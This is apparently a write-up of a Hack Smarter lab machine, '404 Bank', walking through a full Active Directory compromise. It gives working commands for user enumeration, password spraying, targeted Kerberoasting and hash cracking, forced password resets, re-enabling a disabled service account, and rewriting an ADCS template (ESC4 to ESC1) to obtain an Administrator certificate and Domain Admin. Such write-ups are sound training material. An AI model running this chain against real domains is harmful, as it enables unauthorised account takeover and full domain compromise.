# Hack Smarter: 404 Bank (Medium) Writeup

Platform: Hack Smarter Labs · Difficulty: Medium · Type: Active Directory · Completed: Dec 2026 · [🔗 Verified completion](https://www.hacksmarter.org/completion/9e87e7c4bffbe6eb)

404 Bank is a single DC, but the path to it is one of the longer credential chains I've done on this platform. There's no assumed breach here, you start with literally nothing but the website on port 80, and you have to build your own foothold out of a leaked debug string before AD even enters the picture. From there it's a long walk, karl to tom to robert to jan to daniel to webadmin to svc.services, with each account either handing you the next one's password or holding the AD right that resets it. The finale is ADCS, specifically an ESC4 template you can rewrite into ESC1 and use to mint an Administrator certificate.

Two things set the tone for the whole box. First, it's got a sense of humour, the whole thing is themed as a shady Texan bank and the zip password is literally a motto printed on the about page. Second, and more usefully, almost every roadblock I hit was a typo, mine or a misread colour, not the box fighting back. I'm leaving those mistakes in because they're the realistic part. The other genuine gotcha is right at the end: the service account you work so hard to reach ships disabled, and if you don't notice that you'll waste an hour thinking the ADCS chain is broken when it's fine.

One host, Server 2019:

```
DC-404      10.1.120.97
```

Domain is `404finance.local`. No creds provided, the website is the entire starting point.

Flag is root on the DC, so full domain compromise.

## 1. Recon

Standard full-ish TCP sweep first, then a version scan on the interesting ports. It's a textbook DC: DNS, Kerberos, LDAP/LDAPS, SMB, global catalog, RDP, WinRM, and IIS on 80.

```bash
nmap -Pn -p- --min-rate 5000 10.1.120.97 -oA scans/404_full
```

![nmap top ports](screenshots/01_nmap_top.png)

```bash
nmap -Pn -sCV -p53,80,88,135,139,445,464,593,636,3269,3268,3389,5985 10.1.120.97 -oA scans/404_svc
```

![nmap version scan](screenshots/02_nmap_sv.png)

The cert SAN gives me the DC name straight away, `DC-404.404finance.local`, and the LDAP banner confirms the domain. Dropped both into `/etc/hosts` so Kerberos behaves later.

```bash
echo '10.1.120.97  404finance.local dc-404.404finance.local dc-404 DC-404' | sudo tee -a /etc/hosts
```

## 2. Web recon

Port 80 is "404 Finance Group" on IIS. The site is small but every page is doing something for you. The services page pushes a desktop app, **CorpBankDialer.exe**, with a download link.

![services page and the CorpBankDialer download](screenshots/03_web_services.png)

The about page has a "Meet Our Team" section, and this is your userlist. Three names with role hints: **Alex Meier** (Web Administrator, and his card literally says he "has a fable with port 5000, but the admin blocks all outbound traffic", keep that in your back pocket), **Robert Graef** (Rights Coordinator, "knows every user's access level better than their own birthdays, sets policies before breakfast"), and **Karl Hackermann** (IT Security Analyst).

![meet our team](screenshots/04_web_team.png)

Grabbed the exe and ran strings over it. Buried in there is a DEBUG line with a base64 blob, which is the kind of thing a dev leaves in and forgets. Decoding it gives a 32 character hex string, so an MD5.

```bash
strings CorpBankDialer.exe | grep -i debug
echo 'ZGQyZWYzNDUzMGRlN2U1YmVmMjJhMDVlN2U1ZGQxNzg=' | base64 -d; echo
```

![base64 decode to an md5](screenshots/05_base64_decode.png)

Threw the hash at CrackStation and it's a known one, `Password123!!`. No username attached to it, which is the whole point, I need to figure out who it belongs to.

![crackstation cracks the md5](screenshots/06_crackstation.png)

## 3. Building a userlist and validating with Kerberos

Turned the three real names into every sensible username format with username-anarchy, seeded from a `names.txt` of the team members.

```bash
./username-anarchy -i ~/hsm/names.txt > users.txt
cat users.txt
```

![username-anarchy output](screenshots/07_usernames.png)

Then kerbrute to see which of those formats actually exist in the domain. Kerbrute is the right tool here because it's pre-auth, no password needed, it just asks the KDC whether each name is real. Two come back valid: **karl.hackermann** and **robert.graef**.

```bash
kerbrute userenum -d 404finance.local --dc 10.1.120.97 users.txt
```

![kerbrute valid usernames](screenshots/08_kerbrute.png)

## 4. Spraying to the foothold

Now I've got a cracked password with no owner and a list of valid names, so I spray the one against the other. `--continue-on-success` so it doesn't stop at the first hit.

```bash
nxc smb 10.1.120.97 -u users.txt -p 'Password123!!' --continue-on-success
```

![spray lands on karl.hackermann](screenshots/09_spray_karl.png)

It's **karl.hackermann : Password123!!**. First real account on the box.

## 5. Enumerating as karl

With a working account I pull everything SMB and LDAP will give me. Users first, and the descriptions are handy here, **svc.services** is flagged as a "service account for requesting certificates", which is a giant neon sign pointing at ADCS for later.

```bash
nxc smb 10.1.120.97 -u karl.hackermann -p 'Password123!!' --users
```

![domain users](screenshots/10_users.png)

Password policy and shares. Nothing non-standard in the shares, just the defaults, so this box isn't a share-looting one like some others.

```bash
nxc smb 10.1.120.97 -u karl.hackermann -p 'Password123!!' --pass-pol
nxc smb 10.1.120.97 -u karl.hackermann -p 'Password123!!' --shares
```

![password policy](screenshots/11_passpol.png)
![shares](screenshots/12_shares.png)

Checked WinRM too, karl can't shell in. He's a looting account for now.

![winrm denied for karl](screenshots/13_winrm_karl.png)

Since the description screamed certificates, I confirmed the CA exists with the adcs module. There it is, PKI Enrollment Server on DC-404, CA name **404finance-DC-404-CA**. Parked for the endgame.

```bash
nxc ldap 10.1.120.97 -u karl.hackermann -p 'Password123!!' -M adcs
```

![adcs enrollment server found](screenshots/14_adcs.png)

Ran the usual roasting and delegation checks while I was in LDAP. AS-REP, plain kerberoast and delegation all come back empty, so there's no easy roast off the bat. The way forward is going to be an ACL, not a roastable SPN.

```bash
nxc ldap 10.1.120.97 -u karl.hackermann -p 'Password123!!' --kerberoasting kerb.out
nxc ldap 10.1.120.97 -u karl.hackermann -p 'Password123!!' --asreproast asrep.out
nxc ldap 10.1.120.97 -u karl.hackermann -p 'Password123!!' --find-delegation
```

![ldap roasting checks come up empty](screenshots/15_ldap_roast.png)

## 6. BloodHound and a targeted Kerberoast

Collected the graph as karl and marked him owned.

```bash
bloodhound-python -d 404finance.local -u karl.hackermann -p 'Password123!!' -ns 10.1.120.97 -c All --zip
```

karl has **GenericWrite** over **tom.reboot**. GenericWrite on a user is enough to write a fake SPN onto that account, roast it, and then strip the SPN back off. That's a targeted Kerberoast, and it's exactly why the earlier blanket roast found nothing, tom has no SPN until I give him one.

![karl GenericWrite over tom.reboot](screenshots/16_bh_karl_tom.png)

```bash
python3 targetedKerberoast.py -v -d 404finance.local -u karl.hackermann -p 'Password123!!' --dc-ip 10.1.120.97
```

![targeted kerberoast on tom.reboot](screenshots/17_targetedkerberoast.png)

Dropped the TGS hash into hashcat with rockyou and it fell in about ten seconds.

```bash
hashcat -m 13100 tom.hash /usr/share/wordlists/rockyou.txt
```

![hashcat cracks tom.reboot](screenshots/18_hashcat_tom.png)

That gives **tom.reboot : P@ssw0rd123**. Confirmed it over SMB.

```bash
nxc smb 10.1.120.97 -u tom.reboot -p 'P@ssw0rd123'
```

![tom.reboot valid](screenshots/19_nxc_tom.png)

## 7. The ForceChangePassword chain begins

Back in BloodHound, tom.reboot has **ForceChangePassword** over **robert.graef**. ForceChangePassword means I can set robert's password outright without knowing the old one.

![tom.reboot ForceChangePassword robert.graef](screenshots/20_bh_tom_robert.png)

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u tom.reboot -p 'P@ssw0rd123' set password robert.graef 'Chr1spagpag123!'
```

![reset robert.graef](screenshots/21_reset_robert.png)

robert is the "Rights Coordinator" and the graph proves the flavour text right, he has a pile of outbound control: **WriteAccountRestrictions** over a stack of users including svc.services, and **AddMember** on the **Remote Desktop Users** group. That AddMember is my way onto the box, and the WriteAccountRestrictions on svc.services is what re-enables the service account at the end, though I didn't know that yet.

![robert.graef outbound control](screenshots/22_bh_robert.png)

```bash
nxc smb 10.1.120.97 -u robert.graef -p 'Chr1spagpag123!'
```

![robert.graef valid](screenshots/23_nxc_robert.png)

## 8. RDP as robert

robert has no WinRM, so to get an interactive session I add him to Remote Desktop Users with his own AddMember right and RDP in. This first bloodyAD add is where I burned time: I typed the group as `Renote Desktop Users` and got a `NoResultError, No object found`, which reads like a permissions problem but is just a fat-fingered group name. Read the object name in the error, not the error type.

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u robert.graef -p 'Chr1spagpag123!' add groupMember 'Remote Desktop Users' robert.graef
```

![add robert to Remote Desktop Users](screenshots/24_rdu_robert.png)

RDP itself needed a couple of fixes. The old host cert was cached from an earlier attempt so FreeRDP refused the connection, and there was a stale realm in my krb5.conf, so I delete the cached cert, pass `/cert:ignore`, and force the domain with `/d:` so it falls back to NTLM cleanly.

```bash
rm -f ~/.config/freerdp/server/10.1.120.97_3389.pem
xfreerdp3 /v:10.1.120.97 /u:robert.graef /p:'Chr1spagpag123!' /d:404finance.local /cert:ignore /drive:kali,/home/kali/hsm/rdpshare +clipboard /dynamic-resolution
```

![RDP session as robert](screenshots/25_rdp_robert.png)

## 9. robert to jan to the credential email

The graph has robert sitting on **ForceChangePassword** over **jan.tresor** as well. Same move, reset jan and add him to Remote Desktop Users so I can RDP as him too.

![robert ForceChangePassword jan.tresor](screenshots/26_bh_robert_jan.png)

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u robert.graef -p 'Chr1spagpag123!' set password jan.tresor 'Chr1spagpag123!'
bloodyAD --host 10.1.120.97 -d 404finance.local -u robert.graef -p 'Chr1spagpag123!' add groupMember 'Remote Desktop Users' jan.tresor
```

![reset jan.tresor](screenshots/27_reset_jan.png)
![add jan to Remote Desktop Users](screenshots/28_rdu_jan.png)

RDP in as jan and dig through his profile. The reason jan matters is sitting in his Thunderbird, an email from Administrator titled "Access Credentials, Don't Tell Anyone (Except Daniel)". It hands over **daniel.hoffmann**'s password in plaintext and even tells him to delete the email afterwards, which of course nobody did.

![jan.tresor RDP desktop](screenshots/29_rdp_jan.png)
![the credentials email in Thunderbird](screenshots/30_email_daniel.png)

That's **daniel.hoffmann : RemoteAccess!2024**, straight from the message body, no reset needed.

## 10. daniel and the user flag

daniel has no WinRM either, so one more AddMember off robert to get daniel into Remote Desktop Users, then RDP in as daniel.

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u robert.graef -p 'Chr1spagpag123!' add groupMember 'Remote Desktop Users' daniel.hoffmann
```

![add daniel to Remote Desktop Users](screenshots/31_rdu_daniel.png)

The user flag is on daniel's desktop.

```cmd
type C:\Users\daniel.hoffmann\Desktop\user.txt
```

![user flag on daniel's desktop](screenshots/32_user_flag.png)

## 11. daniel to webadmin and the internal panel

BloodHound shows daniel with **ForceChangePassword** over **webadmin**, which is the account Alex's team card hinted at ("port 5000, admin blocks all outbound traffic"). Reset webadmin with daniel's right, then add webadmin to Remote Desktop Users so I can get a session as him.

![daniel ForceChangePassword webadmin](screenshots/33_bh_daniel_webadmin.png)

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u daniel.hoffmann -p 'RemoteAccess!2024' set password webadmin 'Chr1spagpag123!'
```

Same `Renote` typo bit me again on the group add before I caught it.

![the Renote typo error again](screenshots/34_rdu_typo.png)

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u robert.graef -p 'Chr1spagpag123!' add groupMember 'Remote Desktop Users' webadmin
```

![add webadmin to Remote Desktop Users](screenshots/35_rdu_webadmin.png)

RDP as webadmin and check what's listening locally. There's **port 5000** bound on the box, the port from the hint.

```cmd
netstat -ano | findstr LISTENING
tasklist /fi "PID eq 2668"
```

![netstat shows port 5000](screenshots/36_netstat_5000.png)
![the process behind 5000](screenshots/37_tasklist_5000.png)

5000 is firewalled from the VPN (that's the "blocks all outbound traffic" line), so I browse it locally from the box itself in IE. It's a "404 Finance Internal Admin Interface" with a **Download Service Config (.zip)** button that only webadmin can reach. One wrinkle: downloading it needs `http://127.0.0.1` added to IE's Trusted Sites first, and curling the file unauthenticated just returns the login page, so the download has to go through IE's authenticated session. That drops **config_backup.zip** onto the box, which I pull back to Kali.

![the internal admin panel on 5000](screenshots/38_ie_panel.png)
![config_backup.zip retrieved](screenshots/39_ls_zip.png)

## 12. Cracking the zip and the service account

The zip is password protected. The password is hiding in plain sight on the website, the about page has a "True Texan Institution" blurb ending in "as we like to say here in Texas: DontmessWithTexas". That's the password.

![the zip password on the about page](screenshots/42_web_texas.png)

```bash
7z x config_backup.zip -p'DontmessWithTexas'
cat config.dat
```

![7z extracts config.dat](screenshots/41_7z_extract.png)
![config.dat with svc.services creds](screenshots/40_config_dat.png)

config.dat hands over **svc.services : S3rv1cePower2024!**. Ignore the `host = WIN-SRV01` line, that's a red herring, everything lives on DC-404.

## 13. The disabled account trap

Here's the gotcha I warned about up top. Point the svc.services creds at SMB and you get `STATUS_ACCOUNT_DISABLED`, not a logon failure. The password is correct, the account is just switched off.

![svc.services is disabled](screenshots/43_svc_disabled.png)

This is where robert's **WriteAccountRestrictions** over svc.services pays off. That right lets me clear the `ACCOUNTDISABLE` flag in the account's UAC, which re-enables it.

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u robert.graef -p 'Chr1spagpag123!' remove uac svc.services -f ACCOUNTDISABLE
nxc smb 10.1.120.97 -u svc.services -p 'S3rv1cePower2024!'
```

![svc.services authenticates after re-enabling](screenshots/44_svc_enabled.png)

Now svc.services authenticates, and it's the account "for requesting certificates" from way back in the user list. On to ADCS.

## 14. ADCS: ESC4 to ESC1 to Administrator

Run certipy's vuln scan as svc.services. It flags the **Vuln-ESC4** template on **404finance-DC-404-CA**. svc.services has write access over the template object itself, which is ESC4. The template as shipped requires manager approval and an authorized signature, so it isn't directly abusable, but because I can rewrite it, I can just remove those protections and turn it into an ESC1 template.

```bash
certipy find -u svc.services@404finance.local -p 'S3rv1cePower2024!' -dc-ip 10.1.120.97 -vulnerable -stdout
```

![certipy flags the Vuln-ESC4 template](screenshots/45_certipy_find.png)

Grab the Administrator SID first, the issued cert needs it mapped in so the DC accepts it for auth.

```bash
bloodyAD --host 10.1.120.97 -d 404finance.local -u svc.services -p 'S3rv1cePower2024!' get object Administrator --attr objectSid
```

![Administrator objectSid](screenshots/46_admin_sid.png)

Now abuse the ESC4 write to overwrite the template's config with a weak ESC1 one: enrollee supplies subject, Client Authentication EKU, no manager approval. certipy saves the original to a JSON first so it can be restored on a real engagement.

```bash
certipy template -u svc.services@404finance.local -p 'S3rv1cePower2024!' -dc-ip 10.1.120.97 -template Vuln-ESC4 -write-default-configuration
```

![rewriting the template to ESC1](screenshots/47_certipy_template.png)

Then request a certificate as Administrator. This is the step that fought me, and none of it was the attack. The first requests died with the RPC endpoint mapper timing out (port 135 is firewalled from the VPN), and `-web` only chased the DC's internal `192.168.178.x` addresses which don't route over the tunnel. I also spent a minute requesting `Vuln-ECS4`, ESC and ECS transposed, which the CA rejects with `CERTSRV_E_UNSUPPORTED_CERT_TYPE` because that template doesn't exist. Spelling the name right and pinning `-dc-host` plus `-dc-ip` so it went back over RPC against the DC IP got it through.

```bash
certipy req -u svc.services@404finance.local -p 'S3rv1cePower2024!' -ca '404finance-DC-404-CA' -template Vuln-ESC4 -upn administrator@404finance.local -dc-host dc-404.404finance.local -dc-ip 10.1.120.97
```

![administrator.pfx issued](screenshots/48_certipy_req.png)

That writes **administrator.pfx**.

## 15. Domain takeover

PKINIT for a straight hash wasn't cooperating, so I authenticated with the pfx into certipy's LDAP shell instead, which drops me onto the DC acting as Administrator over LDAPS.

```bash
certipy auth -pfx administrator.pfx -dc-ip 10.1.120.97 -ldap-shell
```

![authenticated as Administrator via the pfx](screenshots/49_certipy_auth.png)

From the shell, add svc.services (the account I already control) straight into **Domain Admins**.

```
add_user_to_group svc.services "Domain Admins"
```

![adding svc.services to Domain Admins](screenshots/50_add_da.png)

svc.services is now DA, nxc confirms it with `Pwn3d!`.

```bash
nxc smb 10.1.120.97 -u svc.services -p 'S3rv1cePower2024!'
```

![svc.services is Pwn3d](screenshots/51_pwned.png)

Shell onto the DC over WinRM and read the flag off the Administrator desktop.

```bash
evil-winrm -i 10.1.120.97 -u svc.services -p 'S3rv1cePower2024!'
type C:\Users\Administrator\Desktop\root.txt
```

![administrator directory over winrm](screenshots/52_winrm_admin.png)
![root flag](screenshots/53_root_flag.png)

Rooted. No real exploit anywhere in the chain, a leaked debug hash for the foothold, then eight accounts of ACL abuse and looted passwords feeding into each other, and an ESC4 template you rewrite into your own backdoor at the end. The only things that genuinely slowed me down were my own typos and the service account being disabled, so if you're stuck near the end, check that svc.services is actually enabled before you blame ADCS.
